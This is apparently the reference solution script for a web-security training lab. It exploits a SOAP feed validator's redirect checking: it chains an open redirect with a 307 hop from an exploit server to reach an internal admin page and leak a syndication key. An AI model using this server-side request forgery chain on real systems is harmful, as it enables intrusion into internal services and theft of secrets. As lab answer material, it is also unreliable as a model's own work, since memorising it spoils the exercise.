#!/usr/bin/env python3
"""SOAP-VH-03 · Every hop checked, almost: the reference solution (standard library only).

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

1. Sign in and create an API key (SOAP authenticates with a WS-Security UsernameToken: username and API key).
2. ValidateFeed on an approved feed: valid, 0 redirects.
3. ValidateFeed through Northwind's /out redirect (302) straight to the Ops Console: the fault says redirect 1 is
   not allowed, so 302 hops are checked.
4. Put a page on the exploit server that answers 307 to the Ops Console, and send ValidateFeed through Northwind's
   /out to it: the 302 to the (public) exploit server passes the check, the 307 is never checked, and the fault
   quotes the syndication key page ("Not a valid feed after 2 redirects").
5. Wait until the dashboard shows the lab solved. Exit 0 when solved, 1 when the attempt was refused.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from xml.etree import ElementTree

LAB = "soap-vh-03-307-hop"
NS = "urn:nexalink:feeds"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PW_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
TARGET = "http://admin.nexalink.internal/syndication/key"
NORTHWIND_OUT = "http://www.northwind-news.example/out?url="
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str, cookies: bool = True):
        self.base = base.rstrip("/")
        handlers = [urllib.request.ProxyHandler({}), NoRedirect()]
        if cookies:
            handlers.append(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.opener = urllib.request.build_opener(*handlers)

    def request(self, method: str, path: str, data: bytes | None = None, headers: dict | None = None):
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as resp:
                return resp.status, dict(resp.headers.items()), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, _headers, text = self.request("GET", path)
        m = CSRF.search(text)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1) or m.group(2))

    def form(self, path: str, fields: dict, csrf_from: str = "/"):
        fields = dict(fields, csrf_token=self.csrf(csrf_from))
        return self.request("POST", path, urllib.parse.urlencode(fields).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(app: Client, user: str, password: str) -> None:
    status, _h, _t = app.form("/login", {"username": user, "password": password}, csrf_from="/login")
    if status not in (302, 303):
        raise SystemExit(f"sign-in failed: HTTP {status}")


def api_key(app: Client) -> str:
    for _attempt in range(2):
        status, headers, text = app.form("/settings/api-keys", {"name": "feed validation"}, csrf_from="/settings/api-keys")
        if status in (302, 303):
            _s, _h, text = app.request("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', text)
        if m:
            return html.unescape(m.group(1)).strip()
        _s, _h, page = app.request("GET", "/settings/api-keys")
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):   # at the 10-key limit
            app.form(f"/settings/api-keys/{key_id}/revoke", {}, csrf_from="/settings/api-keys")
    raise SystemExit("no API key was shown")


def validate(soap: Client, user: str, key: str, feed_url: str) -> tuple[int, dict]:
    security = (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{html.escape(user)}'
                f'</wsse:Username><wsse:Password Type="{PW_TEXT}">{html.escape(key)}</wsse:Password>'
                f"</wsse:UsernameToken></wsse:Security>")
    envelope = ('<?xml version="1.0" encoding="utf-8"?><soap:Envelope '
                'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
                f'<soap:Header>{security}</soap:Header><soap:Body><f:ValidateFeed xmlns:f="{NS}">'
                f"<f:FeedUrl>{html.escape(feed_url)}</f:FeedUrl></f:ValidateFeed></soap:Body></soap:Envelope>")
    status, _h, text = soap.request("POST", "/soap/FeedService", envelope.encode(),
                                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#ValidateFeed"'})
    out = {}
    try:
        for el in ElementTree.fromstring(text).iter():
            name = el.tag.rsplit("}", 1)[-1]
            if name in ("Valid", "Title", "Items", "Redirects", "faultcode", "faultstring") and name not in out:
                out[name] = "".join(el.itertext())
    except ElementTree.ParseError:
        out["faultstring"] = text[:300]
    return status, out


def solved(academy: Client, wait: float) -> bool:
    deadline = time.time() + wait
    while True:
        status, _h, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        if time.time() > deadline:
            return False
        time.sleep(0.5)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()

    app, academy = Client(args.app), Client(args.academy)
    soap = Client(args.app, cookies=False)          # WS-Security only, no session cookie
    sign_in(app, args.user, args.password)
    key = api_key(app)
    print("1. signed in and created an API key")

    status, out = validate(soap, args.user, key, "http://www.northwind-news.example/feed.xml")
    print(f"2. approved feed: HTTP {status} Valid={out.get('Valid')} Redirects={out.get('Redirects')}")

    status, out = validate(soap, args.user, key, NORTHWIND_OUT + TARGET)
    print(f"3. 302 straight inside: HTTP {status} {out.get('faultcode')}: {out.get('faultstring')}")

    path = f"/feed-{secrets.token_hex(4)}.xml"
    status, _h, text = academy.form("/exploit/files", {"path": path, "status": "307",
                                                       "headers": f"Location: {TARGET}", "body": ""},
                                    csrf_from="/exploit")
    if status not in (200, 302, 303):
        print(f"could not store the exploit server file: HTTP {status} {text[:200]}")
        return 1
    try:
        hop = "http://exploit.oast.test" + path
        status, out = validate(soap, args.user, key, NORTHWIND_OUT + urllib.parse.quote(hop, safe=":/"))
        fault = out.get("faultstring") or ""
        print(f"4. 302 to the exploit server, then 307 inside: HTTP {status} {out.get('faultcode')}: {fault[:160]}")
    finally:
        academy.form("/exploit/files/delete", {"path": path}, csrf_from="/exploit")
    if "Syndication key" not in fault:
        print("blocked: the redirect chain was refused")
        return 1
    if solved(academy, 20):
        print("5. solved")
        return 0
    print("the key came back, but the dashboard did not show the lab solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
